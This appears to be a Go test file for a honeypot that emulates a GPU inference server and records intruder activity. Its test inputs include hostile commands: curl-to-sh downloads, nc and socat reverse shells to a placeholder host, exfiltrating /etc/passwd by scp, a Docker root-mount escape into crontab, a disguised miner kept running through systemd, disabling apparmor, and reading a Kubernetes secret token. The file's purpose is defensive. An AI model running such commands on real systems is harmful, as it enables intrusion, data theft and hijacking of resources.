package sys

import (
	"bytes"
	"context"
	"encoding/json"
	"encoding/xml"
	"errors"
	"io"
	"net/netip"
	"os"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
	"unicode/utf8"

	_ "github.com/the-it-dept/honeypot/internal/cmds/core" // the text tools attackers pipe ours into
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/identity"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
	"github.com/the-it-dept/honeypot/internal/vfs"
	"github.com/the-it-dept/honeypot/internal/world"
	"github.com/the-it-dept/honeypot/internal/world/box"
)

func TestMain(m *testing.M) {
	pause = func(ctx context.Context, _ *shell.Proc, _ time.Duration) bool { return ctx.Err() == nil }
	os.Exit(m.Run())
}

// seat is one attacker's view of a machine; files and processes last from one line to the next.
type seat struct {
	t    testing.TB
	d    svc.Deps
	mem  *event.Memory
	stop func()
	user string
}

func newSeat(t testing.TB) *seat {
	b := &seat{t: t, user: "root"}
	b.d, b.mem, b.stop = testkit.Deps()
	t.Cleanup(func() { b.stop(); box.Forget(b.d) }) // or its world stays in memory for the rest of the tests
	return b
}

func (b *seat) in(stdin io.Reader, limit time.Duration, line string) (string, int) {
	b.t.Helper()
	var out bytes.Buffer
	ctx, cancel := context.WithTimeout(context.Background(), limit)
	defer cancel()
	src := netip.MustParseAddrPort("198.51.100.7:40000")
	s := shell.New(shell.Options{Deps: b.d, Sess: svc.NewSession(b.d.Bus, "ssh", src, 22), User: b.user, Stdin: stdin, Stdout: &out, Stderr: &out})
	st := s.Run(ctx, line)
	return out.String(), st
}

func (b *seat) run(line string) string {
	b.t.Helper()
	s, _ := b.in(strings.NewReader(""), raced.Limit(10*time.Second), line)
	return s
}

func (b *seat) status(line string) int {
	b.t.Helper()
	_, st := b.in(strings.NewReader(""), raced.Limit(10*time.Second), line)
	return st
}

// has fails unless what line prints contains every want.
func (b *seat) has(line string, want ...string) string {
	b.t.Helper()
	s := b.run(line)
	for _, w := range want {
		if !strings.Contains(s, w) {
			b.t.Errorf("%s: no %q in\n%s", line, w, clip(s, 3000))
		}
	}
	return s
}

func (b *seat) events(k event.Kind) (l []event.Event) {
	b.stop()
	for _, e := range b.mem.Events() {
		if e.Kind == k {
			l = append(l, e)
		}
	}
	return l
}

func first(t testing.TB, re, s string) string {
	t.Helper()
	m := regexp.MustCompile(re).FindStringSubmatch(s)
	if m == nil {
		t.Fatalf("no %s in\n%s", re, clip(s, 2000))
	}
	return m[1]
}

func TestSmiTableIsExactToTheColumn(t *testing.T) {
	b := newSeat(t)
	lines := strings.Split(strings.TrimSuffix(b.run("nvidia-smi"), "\n"), "\n")
	if ok, _ := regexp.MatchString(`^\w{3} \w{3} [ \d]\d \d\d:\d\d:\d\d 2\d{3}       $`, lines[0]); !ok {
		t.Errorf("date line %q", lines[0])
	}
	for i, l := range lines[1:] {
		if n := utf8.RuneCountInString(l); n != 91 && strings.TrimSpace(l) != "" {
			t.Errorf("line %d is %d columns: %q", i+2, n, l)
		}
	}
	row := regexp.MustCompile(`^\|   \d  NVIDIA B300 SXM6 AC            On  \|   00000000:[0-9A-F]{2}:00\.0 Off \|                    0 \|$`)
	n := 0
	for _, l := range lines {
		if row.MatchString(l) {
			n++
		}
	}
	if n != 8 {
		t.Errorf("%d GPU rows, want 8", n)
	}
}

func TestSmiFormsAgree(t *testing.T) {
	b := newSeat(t)
	var want []string
	for _, g := range b.d.Machine.GPUs {
		want = append(want, g.UUID)
	}
	find := regexp.MustCompile(`GPU-[0-9a-f-]{36}`)
	for _, line := range []string{"nvidia-smi -L", "nvidia-smi -q | grep 'GPU UUID'", "nvidia-smi --query-gpu=uuid --format=csv,noheader",
		"cat $(ls -d /proc/driver/nvidia/gpus/*/information | sort)", "nvidia-smi -q -x | grep '<uuid>'"} {
		if got := find.FindAllString(b.run(line), -1); !slices.Equal(got, want) {
			t.Errorf("%s: %v", line, got)
		}
	}
	b.has("nvidia-smi --query-gpu=name,memory.total --format=csv | head -2", "name, memory.total [MiB]\nNVIDIA B300 SXM6 AC, 275040 MiB\n")
	b.has("nvidia-smi -i 0 --query-gpu=memory.total --format=csv,noheader,nounits", "275040\n")
	b.has("nvidia-smi --query-gpu=nonsense --format=csv", `Field "nonsense" is not a valid field to query.`)
	b.has("nvidia-smi --query-compute-apps=pid,process_name --format=csv,noheader", ", VLLM::Worker_TP")
	var any struct {
		GPUs []struct {
			UUID string `xml:"uuid"`
		} `xml:"gpu"`
	}
	if err := xml.Unmarshal([]byte(strings.SplitN(b.run("nvidia-smi -q -x"), "\n", 3)[2]), &any); err != nil || len(any.GPUs) != 8 {
		t.Errorf("-q -x: %v, %d GPUs", err, len(any.GPUs))
	}
}

func TestMemoryAgrees(t *testing.T) {
	b := newSeat(t)
	num := func(line, re string) float64 {
		n, _ := strconv.ParseFloat(first(t, re, b.run(line)), 64)
		return n
	}
	total := num("cat /proc/meminfo", `MemTotal: +(\d+) kB`)
	if got := num("free", `Mem: +(\d+)`); got != total {
		t.Errorf("free total %v, meminfo %v", got, total)
	}
	if got := num("top -bn1", `MiB Mem : *([\d.]+) total`); int(got) != int(total/1024) {
		t.Errorf("top total %v MiB, meminfo %v kB", got, total)
	}
	avail := num("cat /proc/meminfo", `MemAvailable: +(\d+) kB`)
	if got := num("free", `Mem:(?: +\d+){5} +(\d+)`); got < avail*0.98 || got > avail*1.02 {
		t.Errorf("free available %v, meminfo %v", got, avail)
	}
}

func TestProcessesAgree(t *testing.T) {
	b := newSeat(t)
	n := 0
	for _, l := range strings.Split(strings.TrimSpace(b.run("ps -eo pid,comm --no-headers")), "\n") {
		pid, comm, _ := strings.Cut(strings.TrimSpace(l), " ")
		if n%40 == 0 && !strings.Contains("bash ps sshd", comm) {
			if got := strings.TrimSpace(b.run("cat /proc/" + pid + "/comm")); got != strings.TrimSpace(comm) {
				t.Errorf("pid %s is %q in ps, %q in /proc", pid, comm, got)
			}
		}
		n++
	}
	if n < 300 {
		t.Errorf("only %d processes", n)
	}
	pid := strings.TrimSpace(b.run("pidof dockerd"))
	b.has("ps -p "+pid+" -o args=", "/usr/bin/dockerd")
	b.has("tr '\\0' ' ' < /proc/"+pid+"/cmdline", "/usr/bin/dockerd")
	b.has("systemctl status docker", "Main PID: "+pid)
}

func TestProcessorsAgree(t *testing.T) {
	b := newSeat(t)
	n := strconv.Itoa(b.d.Machine.CPUs)
	for line, want := range map[string]string{
		"nproc": n + "\n", "grep -c ^processor /proc/cpuinfo": n + "\n", "getconf _NPROCESSORS_ONLN": n + "\n",
		`lscpu | grep "CPU(s):                "`:                                   n,
		"lscpu -p=cpu | grep -vc '^#'":                                             n + "\n",
		"lscpu | grep 'Model name'":                                                b.d.Machine.CPUModel,
		"grep -m1 'model name' /proc/cpuinfo":                                      b.d.Machine.CPUModel,
		`cat /proc/cpuinfo | grep name | cut -f2 -d: | uniq -c | awk '{print $1}'`: n + "\n",
	} {
		b.has(line, want)
	}
}

func TestUptimeAgrees(t *testing.T) {
	b := newSeat(t)
	up, _ := strconv.ParseFloat(strings.Fields(b.run("cat /proc/uptime"))[0], 64)
	boot := time.Now().Add(-time.Duration(up) * time.Second)
	if d := boot.Sub(b.d.Machine.Boot); d < -2*time.Second || d > 2*time.Second {
		t.Errorf("/proc/uptime puts the boot %v from the machine's", d)
	}
	b.has("who -b", "         system boot  "+b.d.Machine.Boot.UTC().Format("2006-01-02 15:04"))
	b.has("uptime -s", b.d.Machine.Boot.UTC().Format("2006-01-02 15:04"))
	b.has("uptime", "up "+strconv.Itoa(int(up)/86400)+" days")
	b.has("grep btime /proc/stat", strconv.FormatInt(b.d.Machine.Boot.Unix(), 10))
	if n := strings.Count(b.run("last"), "\n"); n < 10 {
		t.Errorf("last has %d lines", n)
	}
}

func TestDisksNetworkAndNamesAgree(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	for _, x := range world.Mounts(m) {
		if strings.HasPrefix(x.Source, "/dev/") {
			b.has("cat /proc/mounts", x.Source+" "+x.Target+" ")
			b.has("mount", x.Source+" on "+x.Target+" ")
			b.has("df", x.Source)
		}
	}
	b.has("cat /etc/hostname; hostname; uname -n; hostnamectl", strings.Repeat(m.Hostname+"\n", 3), "Static hostname: "+m.Hostname)
	mac := strings.TrimSpace(b.run("cat /sys/class/net/eno1/address"))
	for _, line := range []string{"ip link show eno1", "ifconfig eno1", "ip a"} {
		b.has(line, mac)
	}
	b.has("ip -4 a; hostname -I; ifconfig", "inet "+m.PrivateIP.String(), m.PrivateIP.String()+" ")
	gw := m.Gateway.String()
	b.has("ip r", "default via "+gw)
	b.has("arp -an; cat /proc/net/arp; ip neigh", "("+gw+")", gw+" ")
	b.has("lspci | grep -i nvidia | grep 3D", "3D controller: NVIDIA Corporation")
	if n := strings.Count(b.run("lspci -d 10de: | grep 3D"), "\n"); n != 8 {
		t.Errorf("lspci has %d GPUs", n)
	}
	b.has("uname -a", "Linux "+m.Hostname+" "+m.Versions.Kernel)
	b.has("df -h | head -n 2", "Size  Used Avail Use% Mounted on\n")
}

// A miner's first act is often to clear out the competition.
func TestKillingTheWorkersFreesTheGPUs(t *testing.T) {
	b := newSeat(t)
	b.has("nvidia-smi", "VLLM::Worker_TP")
	b.run("pkill -9 -f VLLM")
	s := b.has("nvidia-smi", "No running processes found")
	if strings.Contains(s, "93%") {
		t.Error("the GPUs are still busy")
	}
	if st := b.status("curl -s localhost:8000/v1/models"); st != 7 && st != 52 { // Docker's proxy may be back before the server is
		t.Errorf("the model still answers: %d", st)
	}
	if s := b.run("docker ps | grep vllm"); s != "" && !strings.Contains(s, "second") { // its restart policy may bring it back
		t.Errorf("its container is still up:\n%s", s)
	}
	if l := b.events(Kill); len(l) == 0 || !strings.Contains(l[0].Command, "pkill") {
		t.Errorf("events %+v", l)
	}
}

func TestServicesPersist(t *testing.T) {
	b := newSeat(t)
	b.run(`mkdir -p /tmp/.x; printf '\177ELF\2\1\1\0\0\0\0\0\0\0\0\0\2\0\076\0xxxxxxxxxxxxx' > /tmp/.x/kworker; chmod +x /tmp/.x/kworker`)
	b.run(`printf '[Unit]\nDescription=Kernel helper\n[Service]\nExecStart=/tmp/.x/kworker -o pool.example.test:3333\n[Install]\nWantedBy=multi-user.target\n' > /etc/systemd/system/khelper.service`)
	b.has("systemctl daemon-reload; systemctl enable --now khelper", "Created symlink /etc/systemd/system/multi-user.target.wants/khelper.service")
	b.has("systemctl status khelper", "Kernel helper", "active (running)", "/tmp/.x/kworker")
	b.has("ps aux", "/tmp/.x/kworker -o pool.example.test:3333")
	b.has("systemctl list-units --type=service", "khelper.service")
	b.run("systemctl stop ufw apparmor")
	b.has("systemctl is-active apparmor", "inactive")
	b.has("systemctl start nosuch", "Unit nosuch.service not found.")
	var found bool
	for _, e := range b.events(Service) {
		found = found || e.Data["unit"] == "khelper" && e.Data["exec"] != nil && strings.Contains(e.Data["exec"].(string), "kworker")
	}
	if !found {
		t.Error("persistence was not recorded")
	}
}

func TestPowerEndsTheSession(t *testing.T) {
	b := newSeat(t)
	if s := b.run("reboot; echo still here"); strings.Contains(s, "still here") {
		t.Errorf("the shell outlived the machine: %q", s)
	}
	b.user = "ops"
	b.has("shutdown -h now; echo still here", "still here")
	if l := b.events(Power); len(l) == 0 || l[0].Command != "reboot" {
		t.Errorf("events %+v", l)
	}
}

func TestPackages(t *testing.T) {
	b := newSeat(t)
	if s := b.run("which masscan"); s != "" {
		t.Fatalf("masscan is there before it is installed: %q", s)
	}
	b.has("apt-get install -y masscan 2>&1", "The following NEW packages will be installed:\n  masscan\n", "Setting up masscan (")
	b.has("which masscan", "/usr/bin/masscan\n")
	b.has("dpkg -l masscan", "ii  masscan")
	b.has("dpkg -s masscan", "Status: install ok installed")
	b.has("apt-get install -y masscan", "masscan is already the newest version (")
	b.has("apt-get remove -y masscan; which masscan; dpkg -s masscan", "Removing masscan (", "is not installed")
	b.has("apt-get install -y no-such-thing; echo $?", "E: Unable to locate package no-such-thing\n100\n")
	b.has("pip3 install --break-system-packages requests==2.1 flask", "Successfully installed requests-2.1 flask-")
	b.has("pip3 list | tr -s ' '", "\nrequests 2.1\n")
	b.has("snap install btop; which btop", "/snap/bin/btop")
	b.user = "ops"
	b.has("apt install nmap; echo $?", "are you root?\n100\n")
	// A package cannot take away or put anything outside the pretend file system's own programs.
	b.user = "root"
	b.has("dpkg -i /etc/passwd", "is not a Debian format archive")
	var got []string
	for _, e := range b.events(Install) {
		got = append(got, e.Command)
	}
	if !slices.Contains(got, "apt-get install -y masscan") || !slices.Contains(got, "snap install btop") {
		t.Errorf("events %q", got)
	}
}

// A package the database lists has its programs, and they run.
func TestInstalledPackagesHaveTheirPrograms(t *testing.T) {
	b := newSeat(t)
	for _, x := range world.Packages(b.d.Machine) {
		if _, ok := archive[x.Name]; !ok {
			continue
		}
		for _, prog := range programs(x.Name) {
			if out, st := b.in(strings.NewReader(""), 5*time.Second, "which "+prog); st != 0 {
				t.Errorf("package %s is installed but %s is not there: %q", x.Name, prog, out)
			}
			if _, ok := shell.Lookup(prog); !ok && prog != "sshd" && prog != "cron" && prog != "kill" { // the daemons, and what the engine has
				t.Errorf("%s does nothing", prog)
			}
		}
	}
}

func TestJQ(t *testing.T) {
	b := newSeat(t)
	b.has(`curl -s 'https://api.ipify.org?format=json' | jq -r .ip; curl -s ipinfo.io | jq .status`, b.d.Machine.PublicIP.String()+"\n429\n")
	b.d.Machine.Story.Network = "AS64500 Example Networks"
	at := b.d.Machine.Story.Site
	b.has(`curl -s ipinfo.io/org; curl -s ipinfo.io/json | jq -r .country; curl -s ipinfo.io/json | jq -r .city; curl -s ipinfo.io/`+b.d.Machine.PublicIP.String()+`/country`, "AS64500 Example Networks\n"+at.CC+"\n"+at.City+"\n"+at.CC+"\n")
	b.has(`for k in countryCode isp as; do curl -s http://ip-api.com/json | jq -r .$k; done; curl -s 'http://ip-api.com/line/?fields=query,countryCode'`, at.CC+"\nExample Networks\nAS64500 Example Networks\n"+at.CC+"\n"+b.d.Machine.PublicIP.String()+"\n")
	b.has(`python3 -c 'import urllib.request, json; print(json.load(urllib.request.urlopen("http://ip-api.com/json"))["countryCode"])'`, at.CC)
	b.has(`echo '{"a":[{"b":1},{"b":"x"}]}' | jq -c '.a[] | .b'; echo '{"a":1}' | jq .; echo '{' | jq .`, "1\n\"x\"\n{\n  \"a\": 1\n}\n", "parse error")
}

func TestDetachedSessions(t *testing.T) {
	b := newSeat(t)
	b.run("screen -dmS miner sh -c 'echo ran > /tmp/ran; sleep 60'")
	b.has("cat /tmp/ran; screen -ls; ps aux", "ran\n", ".miner\t(", "SCREEN -dmS miner")
	b.has("screen -S miner -X quit; screen -ls", "No Sockets found in /run/screen/S-root.")
	b.has("tmux ls", "error connecting to /tmp/tmux-0/default (No such file or directory)")
	b.run("tmux new-session -d -s w 'sleep 60'")
	b.has("tmux ls", "w: 1 windows (created ")
	b.run("tmux kill-server")
	b.has("tmux ls", "no server running")
	b.run("apt-get install -y sshpass")
	b.run("sshpass -p letmein ssh -o StrictHostKeyChecking=no root@203.0.113.77 uptime")
	if l := b.events(event.Login); len(l) != 1 || l[0].Password != "letmein" || l[0].Host != "203.0.113.77" {
		t.Errorf("logins %+v", l)
	}
}

func TestGitCloneRecordsTheURL(t *testing.T) {
	b := newSeat(t)
	b.has("cd /tmp && git clone --depth 1 https://github.com/a/miner.git && ls miner && cd miner && git remote -v", "Cloning into 'miner'...", "README.md", "origin\thttps://github.com/a/miner.git (fetch)")
	b.has("git clone x", "does not exist")
	l := b.events(event.Download)
	if len(l) == 0 || l[0].URL != "https://github.com/a/miner.git" || l[0].File != "/tmp/miner" {
		t.Errorf("events %+v", l)
	}
}

// The mount of the host's root is the usual way out of a container; what is written there has to land.
func TestDockerEscapeReachesTheHost(t *testing.T) {
	b := newSeat(t)
	b.run(`docker run --rm -v /:/mnt --privileged alpine sh -c 'echo "* * * * * root /tmp/x" >> /mnt/etc/crontab'`)
	b.has("tail -1 /etc/crontab", "/tmp/x")
	if s := b.run("ls /mnt"); strings.Contains(s, "etc") {
		t.Errorf("the mount stayed behind: %q", s)
	}
	b.has("docker run --rm -v /:/host alpine chroot /host id -u", "0\n")
	id := strings.TrimSpace(b.run("docker run -d --name web -p 8088:80 nginx sleep 99 2>/dev/null"))
	if len(id) != 64 {
		t.Fatalf("run -d printed %q", id)
	}
	b.has("docker ps", id[:12], "0.0.0.0:8088->80/tcp", "web")
	b.has("docker ps -q --no-trunc", id)
	b.has(`docker inspect -f '{{.State.Status}}' web`, "running")
	b.has("docker rm web", "container is running")
	b.has("docker rm -f web; docker ps -a", "web\n")
	if s := b.run("docker ps -aq"); strings.Contains(s, id[:12]) {
		t.Error("the container is still there")
	}
	b.has("docker exec dcgm-exporter hostname", "executable file not found in $PATH")
	b.has("docker exec "+world.Containers(b.d.Machine)[0].Name+" cat /etc/hostname /etc/os-release", world.Containers(b.d.Machine)[0].ID[:12], "Ubuntu")
	b.has("docker run --rm alpine nosuch; echo $?", "executable file not found in $PATH", "127\n")
	var escapes int
	for _, e := range b.events(Container) {
		if e.Data["escape"] == true {
			escapes++
		}
	}
	if escapes != 2 {
		t.Errorf("%d escapes recorded, want 2", escapes)
	}
}

func TestKubernetes(t *testing.T) {
	b := newSeat(t)
	b.has("kubectl get nodes", b.d.Machine.Hostname, "control-plane")
	b.has("kubectl get secret "+world.ServingOf(b.d.Machine).HubSecret+" -n "+world.ServingOf(b.d.Machine).Namespace+" -o jsonpath='{.data.token}' | base64 -d", world.Bait(b.d.Machine).HF)
	b.has("printf 'apiVersion: v1\\nkind: Pod\\nmetadata:\\n  name: evil\\nspec:\\n  hostPID: true\\n  containers: [{name: c, image: alpine, command: [sleep, 1d]}]\\n' | kubectl apply -f -; kubectl get po", "pod/evil created", "evil   1/1")
	b.has("kubectl delete pod evil; kubectl get pods", `pod "evil" deleted`, "No resources found")
	var list struct{ Items []any }
	if err := json.Unmarshal([]byte(b.run("kubectl get pods -A -o json")), &list); err != nil || len(list.Items) < 20 {
		t.Errorf("-o json: %v, %d items", err, len(list.Items))
	}
	b.has("squeue; sinfo", "NODELIST(REASON)", "alloc "+b.d.Machine.Hostname)
}

func TestFirewallRulesLast(t *testing.T) {
	b := newSeat(t)
	b.run("iptables -A INPUT -s 203.0.113.9 -p tcp --dport 22 -j DROP; iptables -I INPUT -p udp -j ACCEPT")
	b.has("iptables -S INPUT", "-P INPUT ACCEPT\n-A INPUT -p udp -j ACCEPT\n-A INPUT -s 203.0.113.9/32 -p tcp -m tcp --dport 22 -j DROP\n")
	b.has("iptables-save > /tmp/r; iptables -F; iptables -S INPUT; iptables-restore < /tmp/r; iptables -S INPUT", "--dport 22")
	b.has("iptables -D INPUT -p udp -j ACCEPT; iptables -D INPUT -p udp -j ACCEPT", "iptables: Bad rule (does a matching rule exist in that chain?).")
	if len(b.events(Firewall)) == 0 {
		t.Error("nothing recorded")
	}
}

// fetcher answers one URL.
type fetcher struct {
	calls atomic.Int32
	err   error
}

func (f *fetcher) Fetch(_ context.Context, _ netip.Addr, url string) ([]byte, string, error) {
	f.calls.Add(1)
	if f.err != nil {
		return nil, "", f.err
	}
	return []byte("#!/bin/sh\necho fetched " + url + "\n"), "text/plain", nil
}

func TestDownloads(t *testing.T) {
	b := newSeat(t)
	f := &fetcher{}
	b.d.Fetch = f
	b.has("curl -s http://203.0.113.50/x.sh | sh", "fetched http://203.0.113.50/x.sh\n")
	b.has("cd /tmp; wget http://203.0.113.50/y.sh; sh y.sh", "HTTP request sent, awaiting response... 200 OK", "‘y.sh’ saved [", "fetched http://203.0.113.50/y.sh")
	b.has("curl -so /tmp/z http://203.0.113.50/z && cat /tmp/z", "echo fetched")
	// None of these may reach the fetcher: they are this machine, or answered by it.
	before := f.calls.Load()
	b.has("curl -s ifconfig.me", b.d.Machine.PublicIP.String())
	if st := b.status("curl -sm1 http://169.254.169.254/latest/meta-data/"); st != 28 { // it is in a rack, not in a cloud
		t.Errorf("the metadata service: %d", st)
	}
	b.has("curl -s localhost:8000/v1/models", `"object":"list"`)
	for _, h := range []string{"127.0.0.1:1", "localhost:1", "[::1]:1", "0.0.0.0:1", b.d.Machine.PrivateIP.String() + ":1", b.d.Machine.Gateway.String(), "10.0.0.1", "2130706433:1", "0x7f.1:1"} {
		b.run("curl -s -m 1 'http://" + h + "/'")
	}
	if n := f.calls.Load(); n != before {
		t.Errorf("%d requests for the machine's own network reached the fetcher", n-before)
	}
	var x event.Event
	for _, e := range b.events(event.Download) {
		if strings.HasSuffix(e.URL, "/x.sh") {
			x = e
		}
	}
	if len(x.SHA256) != 64 || x.Size == 0 || !strings.Contains(x.Data["args"].(string), "-s") {
		t.Errorf("download event %+v", x)
	}
}

func TestDownloadsThatFail(t *testing.T) {
	for name, f := range map[string]svc.Fetcher{"off": nil, "refused": &fetcher{err: svc.ErrFetchRefused}, "broken": &fetcher{err: errors.New("boom")}} {
		b := newSeat(t)
		b.d.Fetch = f
		if s, st := b.in(strings.NewReader(""), 10*time.Second, "curl -s http://203.0.113.50/x"); s != "" || st != 7 && st != 28 && st != 56 {
			t.Errorf("%s: curl -s printed %q, status %d", name, s, st)
		}
		b.has("curl -sS http://nosuch.invalid/; echo $?", "curl: (6) Could not resolve host: nosuch.invalid\n6\n")
		b.has("wget -O- http://203.0.113.50/x; echo $?", "failed: ", "\n4\n")
		if s := b.run("curl -s http://203.0.113.50/x -v; wget http://203.0.113.50/x"); strings.Contains(s, "refused by") || strings.Contains(s, "boom") || strings.Contains(s, "fetch") {
			t.Errorf("%s: the client gives the honeypot away: %s", name, s)
		}
		if len(b.events(event.Download)) == 0 {
			t.Errorf("%s: not recorded", name)
		}
	}
}

func TestReachingOutIsRecordedAndFails(t *testing.T) {
	b := newSeat(t)
	for _, line := range []string{"nc -w 1 203.0.113.4 4444 -e /bin/sh", "ssh -o BatchMode=yes root@203.0.113.4 id", "telnet 203.0.113.4 23", "socat TCP:203.0.113.4:4444 EXEC:/bin/sh", "scp /etc/passwd x@203.0.113.4:"} {
		if st := b.status(line); st == 0 {
			t.Errorf("%s succeeded", line)
		}
	}
	hosts := map[string]bool{}
	for _, e := range b.events(Connect) {
		hosts[e.Data["tool"].(string)+" "+e.Host] = true
	}
	for _, w := range []string{"nc", "ssh", "telnet", "socat"} {
		if !hosts[w+" 203.0.113.4"] {
			t.Errorf("%s not recorded: %v", w, hosts)
		}
	}
}

// Every command must take rubbish without crashing, hanging or printing without end.
func TestHostileArguments(t *testing.T) {
	b := newSeat(t)
	b.d.Fetch = &fetcher{}
	long := strings.Repeat("A", 5000)
	bad := [][]string{{}, {"-1"}, {"--"}, {"-"}, {""}, {"\xff\xfe\x00\x80"}, {"-n", "99999999999999999999"}, {"-c", "-5"}, {"-i", "NaN"}, {"%s%n%x"}, {"../../../../etc"}, {long}, {"-" + long}, {"--" + long + "=" + long}, {"a", "b", "c", "d", "e"}, {"list"}, {"get"}, {"run"}, {"show"}, {"-h"}, {"--help"}, {"--version"}, {"[[[", "***"}, {"-f"}, {"-o"}, {"1e999", "1e999"}}
	seen := map[string]bool{}
	for name, e := range shell.Programs() {
		if seen[e.Path] || !ours[e.Path] {
			continue
		}
		seen[e.Path] = true
		for _, args := range bad {
			ctx, cancel := context.WithTimeout(context.Background(), 150*time.Millisecond)
			var out bytes.Buffer
			s := shell.New(shell.Options{Deps: b.d, Sess: svc.NewSession(b.d.Bus, "ssh", netip.MustParseAddrPort("198.51.100.8:1"), 22), User: "root", Stdin: strings.NewReader("\xff\x00\n"), Stdout: &out, Stderr: io.Discard})
			line := name
			for _, a := range args {
				line += " '" + a + "'"
			}
			start := time.Now()
			s.Run(ctx, line)
			cancel()
			if d := time.Since(start); d > raced.Limit(3*time.Second) {
				t.Errorf("%s ran for %v", clip(line, 100), d)
			}
			if out.Len() > 4<<20 {
				t.Errorf("%s printed %d bytes", clip(line, 100), out.Len())
			}
		}
	}
	if len(seen) < 100 {
		t.Errorf("only %d commands tried", len(seen))
	}
	for _, e := range b.events(event.Internal) {
		t.Errorf("a command crashed: %v\n%v", e.Data["panic"], e.Data["stack"])
	}
}

func TestLoopsEndWithTheSession(t *testing.T) {
	b := newSeat(t)
	for _, line := range []string{"nvidia-smi -l 1", "nvidia-smi dmon", "vmstat 1", "iostat 1", "ping 203.0.113.9", "journalctl -f", "docker logs -f vllm-kimi", "docker stats", "top -b -d 0.1", "free -s 1", "nc -lvp 4444", "sar 1", "dmesg -w", "tail -f /var/log/syslog | cat", "socat TCP-LISTEN:4444 -", "kubectl port-forward x 80:80"} {
		start := time.Now()
		b.in(strings.NewReader(""), 300*time.Millisecond, line)
		if d := time.Since(start); d > raced.Limit(2*time.Second) {
			t.Errorf("%s ran %v past the end of its session", line, d)
		}
	}
}

func TestLoopsEndWhenNobodyReads(t *testing.T) {
	b := newSeat(t)
	start := time.Now()
	b.has("nvidia-smi -l 1 | head -5", "NVIDIA-SMI")
	if d := time.Since(start); d > raced.Limit(4*time.Second) {
		t.Errorf("it ran for %v after head was gone", d)
	}
}

// No question leaves the machine, so a name is answered from the table of public ones or not at all: an address made up
// for it would be somebody's, or one that no public name has.
func TestLookups(t *testing.T) {
	b := newSeat(t)
	m := b.d.Machine
	b.wants("dig +short pool.attacker.shop; echo $?", "0\n")
	b.has("dig pool.attacker.shop", "status: SERVFAIL")
	b.has("host nosuch.invalid; host pool.attacker.shop", "not found: 3(NXDOMAIN)", "not found: 2(SERVFAIL)")
	b.has("ping -c1 pool.attacker.shop 2>&1; echo $?", "ping: pool.attacker.shop: Temporary failure in name resolution", "2")
	b.has("ping -c1 nosuch.invalid 2>&1", "ping: nosuch.invalid: Name or service not known")
	b.has("curl http://pool.attacker.shop/x 2>&1", "curl: (6) Could not resolve host: pool.attacker.shop")
	b.has("wget http://pool.attacker.shop/x 2>&1", "Resolving pool.attacker.shop (pool.attacker.shop)... failed: Temporary failure in name resolution.", "wget: unable to resolve host address ‘pool.attacker.shop’")
	b.has("dig +short one.one.one.one", "1.1.1.1\n")
	b.wants("dig +short -x 8.8.8.8", "dns.google.\n")
	b.wants("echo 192.0.2.9 pool.attacker.shop >> /etc/hosts; getent hosts pool.attacker.shop | awk '{print $1}'", "192.0.2.9\n")
	// Everything that is asked for the machine's own address says the same.
	b.wants("dig +short myip.opendns.com @resolver1.opendns.com", m.PublicIP.String()+"\n")
	b.wants("curl -s ifconfig.me", m.PublicIP.String())
	for _, e := range b.events(event.DNSQuery) {
		if e.Host == "pool.attacker.shop" {
			return
		}
	}
	t.Error("the name is not in the log")
}

// monitor is what a terminal shows, and knows when it last changed.
type monitor struct {
	mu   sync.Mutex
	text bytes.Buffer
	seen int
}

func (s *monitor) Write(p []byte) (int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.text.Write(p)
}

func (s *monitor) String() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.text.String()
}

// settle waits until something new has come and no more follows. Nothing comes of what is typed blind.
func (s *monitor) settle(ctx context.Context) {
	old := s.seen
	for i := 0; ctx.Err() == nil && (s.seen == old && i < 5 || s.seen != len(s.String())); i++ {
		s.seen = len(s.String())
		time.Sleep(200 * time.Millisecond)
	}
}

// console types a command at a login's prompt, then the rest line by line, and returns what the screen got.
func (b *seat) console(typed, line string) string {
	b.t.Helper()
	var out monitor
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	r, w := io.Pipe()
	s := shell.New(shell.Options{Deps: b.d, Sess: svc.NewSession(b.d.Bus, "ssh", netip.MustParseAddrPort("198.51.100.7:40000"), 22), User: b.user, TTY: true, Cols: 120, Rows: 40, Stdin: r, Stdout: &out})
	go func() {
		for _, l := range append(strings.SplitAfter(line+"\n"+typed, "\n"), "exit\n") { // people wait for the prompt
			out.settle(ctx)
			_, _ = io.WriteString(w, l)
		}
	}()
	s.Interactive(ctx)
	if ctx.Err() != nil {
		b.t.Errorf("%s did not end", line)
	}
	_ = r.Close()
	return out.String()
}

func TestFullScreenProgramsQuit(t *testing.T) {
	b := newSeat(t)
	for line, want := range map[string]string{"top": "Tasks:", "htop": "Load average", "nvtop": "B300", "docker stats": "vllm-kimi"} {
		if s := b.console("q", line); !strings.Contains(s, want) {
			t.Errorf("%s: no %q in %q", line, want, clip(s, 1500))
		}
	}
}

func TestPasswordsTypedIntoClientsAreKept(t *testing.T) {
	b := newSeat(t)
	next := world.Peers(b.d.Machine)[0]
	box.Peer(b.d, next.IP) // is made before, or somebody types while it is, and that is echoed as it would be
	if s := b.console("hunter2\n", "ssh -o NumberOfPasswordPrompts=1 -o StrictHostKeyChecking=no ops@"+next.Name); strings.Contains(s, "hunter") {
		t.Errorf("the password was echoed: %q", s)
	}
	var got []string
	for _, e := range b.events(event.Login) {
		got = append(got, e.Password)
	}
	if !slices.Contains(got, "hunter2") {
		t.Errorf("logins %q", got)
	}
}

func TestTheOtherModelIsConsistentToo(t *testing.T) {
	b := newSeat(t)
	b.d.Machine = identity.New(identity.Seed("other"), "b200", netip.MustParseAddr("203.0.113.10"), testkit.Now)
	b.d.Homes = vfs.NewHomes(world.Build(b.d.Machine, testkit.Now), 4)
	for i, l := range strings.Split(strings.TrimSpace(b.run("nvidia-smi")), "\n") {
		if i > 0 && len(strings.TrimSpace(l)) > 0 && utf8.RuneCountInString(l) != 91 {
			t.Errorf("line %d: %q", i+1, l)
		}
	}
	b.has("nvidia-smi -L", "NVIDIA B200", b.d.Machine.GPUs[7].UUID)
